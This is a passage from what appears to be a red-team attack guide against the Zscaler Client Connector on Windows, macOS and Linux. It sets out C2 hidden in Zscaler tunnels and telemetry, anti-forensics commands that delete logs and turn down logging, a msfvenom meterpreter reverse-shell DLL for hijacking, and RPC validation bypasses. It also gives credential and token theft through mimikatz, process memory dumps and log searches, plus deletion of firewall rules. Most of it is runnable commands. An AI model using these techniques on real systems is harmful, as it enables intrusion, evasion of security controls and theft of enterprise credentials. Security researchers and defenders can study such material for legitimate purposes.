│  │   ├── Inject C2 traffic into this tunnel → Appears as Zscaler traffic
│  │   ├── Detection: Very difficult (hidden in legitimate Zscaler traffic)
│  │   └── ✅ SUCCESS — nearly undetectable C2 [LOW detection]
│  │
│  ├── Abuse Zscaler's DNS:
│  │   ├── ZCC may use Zscaler DNS → Your C2 DNS queries blend in
│  │   └── ✅ SUCCESS [LOW]
│  │
│  └── Abuse Zscaler's log/telemetry channel:
│      ├── ZDX sends telemetry data → Inject data into telemetry
│      └── ✅ SUCCESS — exfil via Zscaler's own reporting channel [LOW]
│
└─[POST-05] Anti-forensics in Zscaler environment [MEDIUM]
   │  Prereq: Admin/SYSTEM access
   │
   ├── Clear Zscaler logs:
   │   ├── del C:\ProgramData\Zscaler\ZSAService_*.log
   │   ├── Note: Zscaler cloud retains logs independently
   │   └── Local cleanup only reduces endpoint forensics → [MEDIUM]
   │
   ├── Modify Zscaler log settings:
   │   ├── Reduce log verbosity via registry
   │   ├── reg add "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v LogLevel /t REG_DWORD /d 0 /f
   │   └── ✅ SUCCESS — reduced logging [MEDIUM]
   │
   └── Timestamp manipulation:
       ├── Touch Zscaler files to match original timestamps
       └── Modify registry LastWrite times

   PHASE 8 COMPLETE
```

---

# PART 2: Zscaler Client Connector Internals & Reverse Engineering

---

## Windows Client Connector

### Installed Services

| Service Name | Display Name | Binary Path | Run As | Startup | Purpose |
|---|---|---|---|---|---|
| `ZSAService` | Zscaler Service | `C:\Program Files\Zscaler\ZSAService\ZSAService.exe` | `LocalSystem` (NT AUTHORITY\SYSTEM) | Automatic | Main service — policy enforcement, RPC server for ZSATray, network filtering, config management |
| `ZSATunnel` | Zscaler Tunnel | `C:\Program Files\Zscaler\ZSATunnel\ZSATunnel.exe` | `LocalSystem` | Automatic | Packet-level tunneling (Z-Tunnel 2.0), TLS tunnel management, traffic forwarding to ZENs |
| `ZSAUpdater` | Zscaler Updater | `C:\Program Files\Zscaler\ZSAUpdater\ZSAUpdater.exe` | `LocalSystem` | Automatic | Periodic update checks, download and install updates, autoupdater log management |
| N/A (Process) | ZSATray | `C:\Program Files\Zscaler\ZSATray\ZSATray.exe` | Current User | Auto (Run key) | System tray UI, user-facing interface, SSO/authentication UI, sends RPC to ZSAService |
| N/A (Process) | ZSATrayManager | `C:\Program Files\Zscaler\ZSATray\ZSATrayManager.exe` | `LocalSystem` | Spawned by ZSAService | Privileged operations requested by ZSATray via RPC, file operations, app revert |

#### Service Enumeration Commands

```powershell
# Full service detail
sc.exe qc ZSAService
sc.exe qc ZSATunnel
sc.exe qc ZSAUpdater

# Service permissions (DACL)
sc.exe sdshow ZSAService
# Decode: D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)...

# Sysinternals accesschk — check for weak permissions
accesschk.exe -uwcqv "Everyone" ZSAService
accesschk.exe -uwcqv "Authenticated Users" ZSAService
accesschk.exe -uwcqv "BUILTIN\Users" ZSAService
accesschk.exe -uwcqv "INTERACTIVE" ZSAService

# Check all Zscaler services at once
foreach ($svc in @("ZSAService","ZSATunnel","ZSAUpdater")) {
    Write-Host "`n=== $svc ===" -ForegroundColor Cyan
    sc.exe qc $svc
    sc.exe sdshow $svc
    accesschk.exe -uwcqv "Everyone" $svc 2>$null
}

# Check startup registry entries
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" | findstr -i zscaler
reg query "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" | findstr -i zscaler

# Check driver
driverquery /v | findstr -i zscaler
fltmc instances | findstr -i zscaler
```

### Key Directories and Files

```
C:\Program Files\Zscaler\
├── ZSAService\
│   ├── ZSAService.exe          — Main service binary (native C/C++)
│   ├── ZSAHelper.dll           — Helper functions for ZSAService
│   ├── ZscalerService.dll      — Core service logic
│   ├── libcurl.dll             — HTTP client library (cURL)
│   ├── libssl-*.dll            — OpenSSL libraries
│   ├── libcrypto-*.dll         — OpenSSL crypto
│   ├── zlib1.dll               — Compression library
│   ├── npcap\                  — Packet capture drivers
│   └── config\                 — Configuration files
│
├── ZSATunnel\
│   ├── ZSATunnel.exe           — Tunnel service binary (native C/C++)
│   ├── ZscalerTunnel.dll       — Core tunnel logic
│   ├── wintun.dll              — WireGuard TUN driver interface
│   ├── npcap-*.dll             — Packet capture
│   └── tunnel_config\          — Tunnel configuration
│
├── ZSATray\
│   ├── ZSATray.exe             — Tray application (.NET Framework/WPF)
│   ├── ZSATrayManager.exe      — Privileged operations (.NET or native)
│   ├── ZSATrayHelper.dll       — RPC client helper (.NET)
│   ├── Newtonsoft.Json.dll     — JSON serialization
│   ├── MaterialDesignThemes.*.dll — UI framework
│   └── Various .NET UI DLLs
│
├── ZSAUpdater\
│   ├── ZSAUpdater.exe          — Update service binary
│   ├── Zscalerappupdater.exe   — Application updater
│   └── update_staging\         — Temporary update directory
│
├── RevertZcc\
│   ├── revertzcc.exe           — Previous version installer
│   └── <old_version_installer>.exe
│
└── ZSADriver\  (if present)
    ├── ZscalerFilter.sys       — Kernel-mode network filter driver
    └── ZscalerWFP.sys          — Windows Filtering Platform driver

C:\ProgramData\Zscaler\
├── ZSAService_<date>.log       — Service logs
├── ZSATunnel_<date>.log        — Tunnel logs
├── ZSAUpdater_<date>.log       — Updater logs
├── ZSATray_<date>.log          — Tray application logs
├── ZSATrayManager_<date>.log   — TrayManager logs
├── config.json                 — Configuration cache
├── policy\                     — Cached policy files
├── certs\                      — Certificate storage
└── nxlog\                      — Network event logs
```

### Key DLLs Analysis

#### ZSATrayHelper.dll (.NET Assembly)

```
Purpose:      RPC communication between ZSATray (user) and ZSATrayManager (SYSTEM)
Type:         .NET Framework assembly
Decompilable: YES — use dnSpy or ILSpy
Signed:       YES — Zscaler, Inc. Authenticode signature
IPC:          MS-RPC (sendZSATrayManagerCommand native method)
Attack value: HIGH — contains RPC protocol implementation, command codes, serialization
```

**Reverse engineering priority: HIGH**

```powershell
# Verify .NET assembly
[System.Reflection.AssemblyName]::GetAssemblyName("C:\Program Files\Zscaler\ZSATray\ZSATrayHelper.dll")

# Decompile with dnSpy (GUI) or ILSpy CLI
ilspycmd "C:\Program Files\Zscaler\ZSATray\ZSATrayHelper.dll" -o C:\temp\ZSATrayHelper_decompiled\

# Key classes to examine:
# - ZSATrayManagerCommand (RPC command structure)
# - ZSCALER_APP_RPC_COMMAND (enum of all RPC commands)
# - sendZSATrayManagerCommandHelper (RPC dispatch method)
# - NativeMethods (P/Invoke declarations)
```

**Known RPC Commands (from CVE-2023-41973 research):**

```csharp
enum ZSCALER_APP_RPC_COMMAND {
    DUMP_LOGS = 1,
    CHANGE_ZIA_STATE = 10,
    CHANGE_ZPA_STATE = 20,
    // ... 
    PERFORM_APP_REVERT = 90,
    // ... additional commands
}

struct ZSATrayManagerCommand {
    int commandCode;
    string configJson;  // JSON-serialized command data
}
```

#### ZSAService.exe (Native C/C++)

```
Purpose:      Main Zscaler service — policy enforcement, RPC server, network filtering
Type:         Native x64 PE (C/C++)
Decompilable: Partial — use Ghidra or IDA
Signed:       YES — Zscaler, Inc.
IPC:          MS-RPC server (accepts calls from ZSATray/ZSATrayManager)
Attack value: CRITICAL — runs as SYSTEM, handles all security decisions
```

```powershell
# Verify signature
sigcheck.exe -a "C:\Program Files\Zscaler\ZSAService\ZSAService.exe"

# Check imports for interesting APIs
dumpbin /imports "C:\Program Files\Zscaler\ZSAService\ZSAService.exe" | findstr /i "crypt\|cert\|reg\|pipe\|rpc\|token"

# Strings analysis
strings.exe -n 8 "C:\Program Files\Zscaler\ZSAService\ZSAService.exe" > C:\temp\zsaservice_strings.txt
findstr /i "password\|key\|secret\|token\|api\|cert\|debug\|bypass\|admin" C:\temp\zsaservice_strings.txt
```

#### libcurl.dll / libssl-*.dll / libcrypto-*.dll

```
Purpose:      HTTP client and TLS implementation
Type:         Native C libraries
Attack value: MEDIUM — may contain hardcoded TLS settings, certificate pinning logic
              Check for outdated versions with known vulnerabilities
```

```powershell
# Check versions
sigcheck.exe -a "C:\Program Files\Zscaler\ZSAService\libcurl.dll"
strings.exe "C:\Program Files\Zscaler\ZSAService\libcurl.dll" | findstr "libcurl/"
strings.exe "C:\Program Files\Zscaler\ZSAService\libssl-*.dll" | findstr "OpenSSL"
```

#### wintun.dll (WireGuard TUN interface)

```
Purpose:      Virtual network adapter for Z-Tunnel 2.0
Type:         Native driver interface
Attack value: LOW-MEDIUM — standard open-source component, check version
```

### Attack Vectors on Client Components

#### DLL Hijacking / Sideloading Methodology

```powershell
# Step 1: Identify all DLLs loaded by Zscaler processes
# Use Process Monitor with these filters:
#   Process Name contains ZSA
#   Operation is CreateFile
#   Path ends with .dll
#   Result is NAME NOT FOUND (phantom DLL candidates)
#   Result is SUCCESS (loaded DLLs)

# Step 2: Export Process Monitor log and analyze
# Look for DLLs searched in:
#   - Current working directory (may vary)
#   - Windows system directories (C:\Windows\System32\)
#   - Directories in PATH environment variable
#   - Application directory

# Step 3: Check if any PATH directories are writable
$env:PATH -split ';' | ForEach-Object {
    $path = $_
    if (Test-Path $path) {
        $acl = Get-Acl $path
        $acl.Access | Where-Object {
            $_.IdentityReference -match "Users|Everyone|Authenticated" -and
            $_.FileSystemRights -match "Write|Modify|FullControl"
        } | ForEach-Object {
            Write-Host "[VULN] Writable PATH directory: $path" -ForegroundColor Red
            Write-Host "       Identity: $($_.IdentityReference) Rights: $($_.FileSystemRights)"
        }
    }
}

# Step 4: Check Zscaler installation directory permissions
icacls "C:\Program Files\Zscaler\" /T | findstr /i "Users Everyone Authenticated"
icacls "C:\Program Files\Zscaler\ZSAService\" /T
icacls "C:\Program Files\Zscaler\ZSATray\" /T
icacls "C:\Program Files\Zscaler\ZSATunnel\" /T

# Step 5: If writable location found, create DLL payload
# msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<C2> LPORT=443 -f dll -o payload.dll
# Rename to target DLL name and place in writable path
```

**Detection Risk: HIGH** — AV/EDR will likely detect payload DLL

#### Named Pipe Analysis

```powershell
# Enumerate Zscaler named pipes
[System.IO.Directory]::GetFiles("\\.\pipe\") | Where-Object { $_ -match "zscaler|zsa|zsctunnel" }

# Alternative: Sysinternals PipeList
pipelist.exe /accepteula | findstr -i "zscaler\|zsa"

# Check named pipe permissions
# Use accesschk for each discovered pipe
accesschk.exe -wups \\.\pipe\<pipe_name>

# Monitor named pipe creation with Process Monitor
# Filter: Operation is CreateFile, Path contains \Device\NamedPipe\

# Named pipe impersonation (if pipe permissions allow)
# Use tools like:
#   - PrintSpoofer
#   - RoguePotato
#   - Named pipe impersonation scripts (PowerShell)

# Check if we can create pipes before Zscaler (pipe squatting)
# Requires: Know the pipe name, start our listener before Zscaler
# Challenge: Zscaler services start at boot before user logon
```

**Known Zscaler IPC Patterns:**
- ZSATray → ZSATrayManager: MS-RPC (via `sendZSATrayManagerCommand` P/Invoke)
- ZSATrayManager → ZSAService: MS-RPC (validates caller PID, Authenticode, and SID)
- ZSATunnel ↔ ZSAService: Likely local TCP or shared memory

#### RPC Interface Analysis (Detailed)

```csharp
// From decompiled ZSATrayHelper.dll — RPC validation flow:
//
// 1. ZSATray calls sendZSATrayManagerCommand(commandPtr)
// 2. ZSATrayManager.IfCallbackFn validates:
//    a. GetProcessImageFileName(callerPID) → must be Zscaler-signed binary
//    b. Check PID against cached allowed PIDs (FNV-1a hash)
//    c. If cached → skip Authenticode check (VULNERABILITY: CVE-2023-41973)
//    d. If not cached → Authenticode verify → must be signed by Zscaler
//    e. Caller must be SYSTEM or ZSATray.exe
// 3. If validation passes → Execute RPC command
//
// Bypass methods:
// a. Cache collision: Fill cache with many ZSATray PIDs, brute force PID reuse
// b. Process injection: Inject into legitimate ZSATray.exe process
// c. Binary signing: Sign your binary with a stolen/forged Zscaler certificate
```

```powershell
# Enumerate RPC endpoints on the host
# Use RpcView (https://github.com/silverf0x/RpcView)
# Or impacket's rpcdump.py equivalent

# Alternative: Windows built-in
rpcdump.exe /s localhost /i /v | findstr -i "zscaler\|zsa"

# Using PowerShell to find RPC interfaces
Get-WmiObject -Class Win32_Service | Where-Object { $_.Name -like "*ZSA*" } | Select-Object Name, PathName, StartName
```

#### Certificate and Credential Storage

```powershell
# === Certificate Extraction ===

# Find Zscaler root CA in certificate store
certutil -store Root | findstr -A 5 "Zscaler"

# Export Zscaler root CA (public cert)
$certs = Get-ChildItem -Path Cert:\LocalMachine\Root | Where-Object { $_.Subject -like "*Zscaler*" }
foreach ($cert in $certs) {
    Export-Certificate -Cert $cert -FilePath "C:\temp\zscaler_root_$($cert.Thumbprint.Substring(0,8)).cer"
    Write-Host "Exported: $($cert.Subject) [$($cert.Thumbprint)]"
}

# Find device enrollment certificate
Get-ChildItem -Path Cert:\LocalMachine\My | Where-Object { $_.Issuer -like "*Zscaler*" }

# Check for certificates in Zscaler directory
dir "C:\ProgramData\Zscaler\certs\" 2>$null
dir "C:\Program Files\Zscaler\" -Recurse -Include *.cer,*.crt,*.pem,*.pfx,*.p12 2>$null

# === Registry Credential/Token Search ===
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /s 2>$null
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler\ZPA" /s 2>$null

# Look for encoded/encrypted values
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v "DeviceToken" 2>$null
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v "CloudToken" 2>$null
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v "EnrollmentToken" 2>$null

# === Windows Credential Manager ===
cmdkey /list | findstr -i "zscaler"
# For more detail use:
# mimikatz: vault::cred /patch
# Or: vaultcmd /listcreds:{4BF4C442-9B8A-41A0-B380-DD4A704DDB28}

# === DPAPI Protected Data ===
# Check for DPAPI blobs in Zscaler directories
dir "C:\ProgramData\Zscaler\" -Recurse -Include *.blob,*.dpapi 2>$null

# === Process Memory ===
# Dump ZSAService process memory and search for tokens
procdump.exe -ma -accepteula ZSAService.exe C:\temp\zsa_dump.dmp
# Then: strings C:\temp\zsa_dump.dmp | findstr /i "eyJ\|Bearer\|token\|apikey\|password"

# === Environment Variables ===
[System.Environment]::GetEnvironmentVariables("Machine") | Out-String | Select-String "zscaler"
```

#### Log File Analysis

```powershell
# === Log File Locations ===
$logPaths = @(
    "C:\ProgramData\Zscaler\ZSAService_*.log",
    "C:\ProgramData\Zscaler\ZSATunnel_*.log",
    "C:\ProgramData\Zscaler\ZSAUpdater_*.log",
    "C:\ProgramData\Zscaler\ZSATray_*.log",
    "C:\ProgramData\Zscaler\ZSATrayManager_*.log"
)

# Check permissions on log files
foreach ($pattern in $logPaths) {
    $files = Get-Item $pattern -ErrorAction SilentlyContinue
    foreach ($f in $files) {
        Write-Host "`n$($f.FullName)"
        icacls $f.FullName
    }
}

# === Search Logs for Sensitive Data ===

# Tokens and keys
findstr /si "token\|Bearer\|apikey\|api_key\|secret\|password" C:\ProgramData\Zscaler\*.log

# JWT tokens (start with eyJ)
findstr /si "eyJ" C:\ProgramData\Zscaler\*.log

# URLs with credentials
findstr /si "https://.*:.*@\|password=\|token=\|key=" C:\ProgramData\Zscaler\*.log

# Internal hostnames and IPs
findstr /si "10\.\|172\.16\.\|172\.17\.\|172\.18\.\|172\.19\.\|172\.2[0-9]\.\|172\.3[01]\.\|192\.168\." C:\ProgramData\Zscaler\*.log

# Policy and bypass information
findstr /si "bypass\|whitelist\|exclude\|DIRECT\|forwarding" C:\ProgramData\Zscaler\*.log

# Error messages (may reveal internals)
findstr /si "ERR\|FAIL\|error\|exception\|denied\|unauthorized" C:\ProgramData\Zscaler\*.log

# RPC command logging (useful for understanding IPC)
findstr /si "RPC\|command\|PERFORM_APP_REVERT\|DUMP_LOGS" C:\ProgramData\Zscaler\*.log

# Trusted network detection
findstr /si "trusted\|TrustedNetwork\|network detection" C:\ProgramData\Zscaler\*.log

# Cloud instance identification
findstr /si "zscaler.net\|zscalerone\|zscalertwo\|zscalerthree\|zscloud" C:\ProgramData\Zscaler\*.log
```

#### Registry Keys Reference

```
HKLM\SOFTWARE\Zscaler Inc.\Zscaler\
├── CloudName              (REG_SZ)    — Zscaler cloud instance (e.g., "zscalerone.net")
├── UserDomain             (REG_SZ)    — Enrolled organization domain
├── FunctionalVersion      (REG_SZ)    — Installed version string
├── version                (REG_SZ)    — Version number
├── InstallDir             (REG_SZ)    — Installation directory
├── TrustedNetworkName     (REG_SZ)    — Hostname for trusted network detection
├── TrustedNetworkDomain   (REG_SZ)    — Domain for trusted network detection
├── PasswordHash           (REG_SZ)    — Hashed tamper protection password
├── ForwardingProfile      (REG_SZ)    — Active forwarding profile (PAC)
├── strictEnforcement      (REG_DWORD) — Strict enforcement mode (0/1)
├── LogLevel               (REG_DWORD) — Logging verbosity
├── LastUpgradeVersion     (REG_SZ)    — Previous version before upgrade
├── DeviceToken            (REG_SZ)    — Device enrollment token (encrypted)
├── CloudToken             (REG_SZ)    — Cloud authentication token
├── PackageName            (REG_SZ)    — Installation package name
└── ZPA\
    ├── Enabled            (REG_DWORD) — ZPA enabled state
    ├── RegistrationToken  (REG_SZ)    — ZPA registration token
    └── ServerURL          (REG_SZ)    — ZPA broker URL

HKLM\SOFTWARE\Zscaler Inc.\Zscaler\InstallerTempDir\
└── (Temporary installer paths)

HKLM\SYSTEM\CurrentControlSet\Services\ZSAService\
├── ImagePath              — Service binary path
├── Start                  — Startup type (2=Auto, 3=Manual, 4=Disabled)
├── ObjectName             — Service account (LocalSystem)
└── DependOnService        — Service dependencies

HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\
└── Zscaler               — ZSATray.exe path (user-context autostart)
```

---

## macOS Client Connector

### LaunchDaemons and LaunchAgents

```
/Library/LaunchDaemons/
├── com.zscaler.service.plist          — Main Zscaler daemon (runs as root)
├── com.zscaler.tunnel.plist           — Tunnel daemon (runs as root)
└── com.zscaler.updater.plist          — Update daemon (runs as root)

/Library/LaunchAgents/
└── com.zscaler.tray.plist             — Tray application (runs as user)

~/Library/LaunchAgents/
└── (May contain user-specific Zscaler entries)
```

```bash
# Enumerate Zscaler launch items
launchctl list | grep -i zscaler
plutil -p /Library/LaunchDaemons/com.zscaler.service.plist
plutil -p /Library/LaunchDaemons/com.zscaler.tunnel.plist
plutil -p /Library/LaunchAgents/com.zscaler.tray.plist

# Check running processes
ps aux | grep -i zscaler

# Check binary permissions
ls -la /Applications/Zscaler/
ls -la /Library/Application\ Support/Zscaler/
```

### Binary Locations

```
/Applications/Zscaler/
├── Zscaler.app/
│   ├── Contents/MacOS/Zscaler         — Main application binary
│   ├── Contents/Info.plist            — Version and bundle info
│   └── Contents/Frameworks/           — Bundled frameworks
│
/Library/Application Support/Zscaler/
├── ZscalerService                     — Service binary (runs as root)
├── ZscalerTunnel                      — Tunnel binary
├── ZscalerUpdater                     — Update binary
├── config/                            — Configuration files
├── logs/                              — Log files
└── certs/                             — Certificates

/Library/SystemExtensions/
└── com.zscaler.zscaler-extension.systemextension/
    └── Contents/MacOS/com.zscaler.zscaler-extension
    — Network Extension (NEFilterProvider, NEDNSProxyProvider)
```

### System Extension / Network Extension

```bash
# Check installed system extensions
systemextensionsctl list | grep -i zscaler

# Check network extension status
# Network Extensions handle:
#   - DNS proxy (all DNS queries)
#   - Content filter (packet inspection)
#   - Transparent proxy (traffic forwarding)

# Check profiles for Zscaler MDM configuration
profiles list -all | grep -i zscaler
profiles show -type configuration | grep -A 20 "zscaler"
```

### Keychain Storage

```bash
# Search Keychain for Zscaler entries
security find-generic-password -l "Zscaler" /Library/Keychains/System.keychain 2>/dev/null
security find-certificate -a -c "Zscaler" /Library/Keychains/System.keychain
security find-identity -v -p codesigning | grep -i zscaler

# Export Zscaler certificate
security find-certificate -a -c "Zscaler" -p /Library/Keychains/System.keychain > /tmp/zscaler_certs.pem

# Check for Zscaler items in user keychain
security dump-keychain ~/Library/Keychains/login.keychain-db 2>/dev/null | grep -A 5 -i zscaler

# Check Keychain Access Group entitlements
codesign -d --entitlements :- /Applications/Zscaler/Zscaler.app 2>/dev/null
```

### macOS-Specific Attack Vectors

```bash
# === Privilege Escalation Vectors ===

# Check LaunchDaemon plist for writable paths
ls -la /Library/LaunchDaemons/com.zscaler.*.plist

# Check binary permissions
ls -la /Library/Application\ Support/Zscaler/ZscalerService
# If writable → Replace binary → ✅ SUCCESS (runs as root)

# Check for DYLD_INSERT_LIBRARIES opportunity
otool -L /Library/Application\ Support/Zscaler/ZscalerService
# Look for @rpath or relative path libraries

# Check for hardened runtime
codesign -d -vvv /Library/Application\ Support/Zscaler/ZscalerService 2>&1 | grep -i "runtime\|hardened"
# Hardened runtime prevents DYLD_INSERT_LIBRARIES injection

# Check System Extension code signing
codesign -d -vvv /Library/SystemExtensions/*/Contents/MacOS/* 2>&1

# === MDM Profile Analysis ===
# If Zscaler is deployed via MDM, the profile may contain:
#   - Cloud instance URL
#   - Enrollment token
#   - Policy configuration
#   - Certificate data
profiles show -type configuration 2>/dev/null | grep -A 30 -i zscaler

# === Log Analysis (macOS) ===
cat /Library/Application\ Support/Zscaler/logs/*.log 2>/dev/null | head -100
log show --predicate 'process == "ZscalerService"' --last 1h
log show --predicate 'process contains "zscaler"' --last 1h

# === Network Extension bypass ===
# If Network Extension is handling DNS:
#   - Use direct IP connections (bypasses DNS proxy)
#   - Use DoH to external resolver
# If Content Filter is active:
#   - Similar bypass techniques as Windows Z-Tunnel 2.0
```

---

## Linux Client Connector

### Systemd Service Units

```bash
# Enumerate Zscaler services
systemctl list-units | grep -i zscaler
systemctl status zscaler.service
systemctl cat zscaler.service

# Typical service unit location
cat /etc/systemd/system/zscaler.service
# Or
cat /lib/systemd/system/zscaler.service

# Service details
systemctl show zscaler.service | grep -E "ExecStart|User|Group|WorkingDirectory"
```

### Binary and Configuration Locations

```
/opt/zscaler/
├── bin/
│   ├── zscaler                        — Main binary
│   ├── zscaler-cli                    — CLI management tool
│   ├── zscaler-updater                — Update binary
│   └── zscaler-tunnel                 — Tunnel binary
├── etc/
│   ├── zscaler.conf                   — Main configuration
│   ├── policy.json                    — Policy cache
│   └── certs/                         — Certificate storage
├── lib/
│   ├── libzscaler.so                  — Core library
│   ├── libcurl.so.*                   — cURL library
│   └── libssl.so.*                    — OpenSSL library
├── log/
│   ├── zscaler.log                    — Main log
│   ├── tunnel.log                     — Tunnel log
│   └── updater.log                    — Updater log
└── var/
    └── run/                           — Runtime data
```

### Linux-Specific Attack Vectors

```bash
# === Privilege Escalation ===

# Check binary permissions
ls -la /opt/zscaler/bin/
# If suid/sgid → Potential privesc

# Check for suid/sgid binaries
find /opt/zscaler/ -perm -4000 -o -perm -2000 2>/dev/null

# Check service runs as root?
systemctl show zscaler.service | grep "User="
# If User= is empty or root → Runs as root

# Check writable config files
find /opt/zscaler/ -writable 2>/dev/null

# Check file capabilities
getcap /opt/zscaler/bin/* 2>/dev/null

# CVE-2023-28805: Improper Input Validation (pre-1.4.0.105)
# Allows privilege escalation on Linux
# Check version:
/opt/zscaler/bin/zscaler --version 2>/dev/null || /opt/zscaler/bin/zscaler-cli --version

# === PAM Integration ===
# Zscaler may integrate with PAM for authentication
grep -r "zscaler" /etc/pam.d/ 2>/dev/null
ls -la /etc/pam.d/ | grep zscaler

# === Network Namespace ===
# Linux ZCC may use network namespaces
ip netns list | grep -i zscaler
# If in namespace → May be bypassable by running commands in default namespace

# === iptables/nftables rules ===
# ZCC may add firewall rules to enforce traffic forwarding
iptables -L -n -v | grep -i zscaler
iptables -t nat -L -n -v | grep -i zscaler
nft list ruleset | grep -i zscaler

# Bypass: Delete Zscaler iptables rules (requires root)
# iptables -D <chain> <rule_number>

# === Log Analysis ===
cat /opt/zscaler/log/zscaler.log | grep -i "password\|token\|key\|secret\|error\|fail"
journalctl -u zscaler.service | grep -i "password\|token\|key\|secret"

# === Shared Library Hijacking ===
# Check library dependencies
ldd /opt/zscaler/bin/zscaler
# Look for libraries loaded from writable paths

# Check LD_LIBRARY_PATH
echo $LD_LIBRARY_PATH
# If writable directory in LD_LIBRARY_PATH → Library hijacking

# Check RPATH/RUNPATH in binary
readelf -d /opt/zscaler/bin/zscaler | grep -E "RPATH|RUNPATH"
# If relative RPATH → Hijackable
```

---

## Reverse Engineering Methodology

### Lab Setup

```
RECOMMENDED LAB ENVIRONMENT
════════════════════════════

1. Isolated VM (Windows 10/11 Enterprise)
   ├── Install Zscaler Client Connector (obtain legitimate license or trial)
   ├── Disable internet (prevent cloud enforcement during analysis)
   ├── Snapshot before and after installation
   └── Network: Host-only adapter

2. Analysis VM (Windows or Linux)
   ├── Ghidra (free, NSA reverse engineering framework)
   ├── IDA Free / IDA Pro
   ├── dnSpy or ILSpy (for .NET assemblies)
   ├── x64dbg / WinDbg
   ├── Process Monitor (Sysinternals)
   ├── Process Explorer (Sysinternals)
   ├── API Monitor (rohitab.com)
   ├── Wireshark
   ├── RpcView (RPC interface viewer)
   ├── PipeList (Sysinternals)
   ├── AccessChk (Sysinternals)
   ├── Sigcheck (Sysinternals)
   ├── ListDLLs (Sysinternals)
   ├── Strings (Sysinternals)
   └── CFF Explorer / PE-bear

3. Network Infrastructure
   ├── DNS server (for testing DNS tunneling)
   ├── HTTPS server (for testing SSL inspection)
   ├── Packet capture on VM network
   └── Proxy (mitmproxy/Burp) for intercepting ZCC traffic
```

### Step-by-Step Analysis Approach

#### Phase 1: Static Analysis

```bash
# === Step 1: Inventory all binaries ===
# Copy Zscaler installation directory to analysis VM
robocopy "C:\Program Files\Zscaler" "D:\Analysis\Zscaler" /E /COPYALL

# List all executables and DLLs
dir /s /b D:\Analysis\Zscaler\*.exe D:\Analysis\Zscaler\*.dll D:\Analysis\Zscaler\*.sys > D:\Analysis\file_inventory.txt

# === Step 2: Signature Verification ===
# Check all binary signatures
for /r D:\Analysis\Zscaler %f in (*.exe *.dll *.sys) do sigcheck.exe -a "%f" >> D:\Analysis\signatures.txt

# === Step 3: Identify .NET vs Native ===
# .NET assemblies contain a CLI header
for /r D:\Analysis\Zscaler %f in (*.exe *.dll) do (
    dumpbin /headers "%f" 2>nul | findstr /i "clr" >nul && echo .NET: %f >> D:\Analysis\dotnet_assemblies.txt
    dumpbin /headers "%f" 2>nul | findstr /i "clr" >nul || echo NATIVE: %f >> D:\Analysis\native_binaries.txt
)

# === Step 4: String Extraction ===
# Extract strings from all binaries
for /r D:\Analysis\Zscaler %f in (*.exe *.dll) do (
    echo === %f === >> D:\Analysis\all_strings.txt
    strings.exe -n 8 "%f" >> D:\Analysis\all_strings.txt
)

# Search for interesting strings
findstr /i "password\|secret\|key\|token\|api\|debug\|bypass\|admin\|root\|cert\|private" D:\Analysis\all_strings.txt > D:\Analysis\interesting_strings.txt
findstr /i "http://\|https://\|ftp://\|ws://\|wss://" D:\Analysis\all_strings.txt > D:\Analysis\urls.txt
findstr /i "\\\\pipe\\\|namedpipe\|CreateNamedPipe\|ConnectNamedPipe" D:\Analysis\all_strings.txt > D:\Analysis\pipe_refs.txt
findstr /i "AES\|RSA\|SHA\|MD5\|HMAC\|encrypt\|decrypt\|CryptProtectData" D:\Analysis\all_strings.txt > D:\Analysis\crypto_refs.txt
```

```bash
# === Step 5: .NET Assembly Decompilation ===

# Using ILSpy command line:
ilspycmd "D:\Analysis\Zscaler\ZSATray\ZSATray.exe" -p -o D:\Analysis\Decompiled\ZSATray\
ilspycmd "D:\Analysis\Zscaler\ZSATray\ZSATrayHelper.dll" -p -o D:\Analysis\Decompiled\ZSATrayHelper\
ilspycmd "D:\Analysis\Zscaler\ZSATray\ZSATrayManager.exe" -p -o D:\Analysis\Decompiled\ZSATrayManager\

# Using dnSpy (GUI — more interactive for analysis):
# Open ZSATray.exe → Navigate class tree
# Focus areas:
#   1. RPC command handlers
#   2. Authentication logic
#   3. Configuration parsing
#   4. IPC mechanisms
#   5. Crypto operations
#   6. P/Invoke declarations (NativeMethods class)

# Search decompiled code for sensitive patterns:
findstr /sr /i "password\|secret\|key\|token" D:\Analysis\Decompiled\ZSATray\*.cs
findstr /sr /i "Encrypt\|Decrypt\|CryptProtectData" D:\Analysis\Decompiled\ZSATray\*.cs
findstr /sr /i "DllImport\|extern" D:\Analysis\Decompiled\ZSATray\*.cs
findstr /sr /i "RPC\|command\|sendZSATrayManager" D:\Analysis\Decompiled\ZSATray\*.cs
```

```bash
# === Step 6: Native Binary Analysis with Ghidra ===

# Ghidra headless analysis script
analyzeHeadless D:\Analysis\GhidraProject ZscalerProject \
    -import "D:\Analysis\Zscaler\ZSAService\ZSAService.exe" \
    -postScript FindCryptoConstants.java \
    -postScript SearchStrings.java

# Interactive analysis priorities:
# 1. Main service entry point → Identify initialization flow
# 2. RPC server setup → Find RPC interface UUID and dispatch table
# 3. Certificate validation functions → Look for bypasses
# 4. Configuration parsing → Understand config format
# 5. Network communication → Identify TLS setup, cert pinning
# 6. Authentication handlers → Find credential processing
# 7. Update mechanism → Understand download, verify, install flow

# Key functions to find (search by imported API):
# - RpcServerRegisterIf / RpcServerRegisterIf2 (RPC interface)
# - CertVerifyCertificateChainPolicy (certificate validation)
# - CryptProtectData / CryptUnprotectData (DPAPI)
# - CreateService / OpenService (service management)
# - CreateNamedPipe / ConnectNamedPipe (IPC)
# - RegOpenKeyEx / RegQueryValueEx (registry access)
# - WinHttpConnect / InternetOpenUrl (network)

# Ghidra scripting for automated analysis:
# Find all cross-references to sensitive APIs
# Export function call graphs
# Identify crypto key schedules
```

#### Phase 2: Dynamic Analysis

```powershell
# === Step 7: Process Monitor Capture ===
# Start Process Monitor with filters:
#   - Process Name contains ZSA
#   - Include: Registry, File System, Network, Process
#   - Capture for 5-10 minutes of normal operation

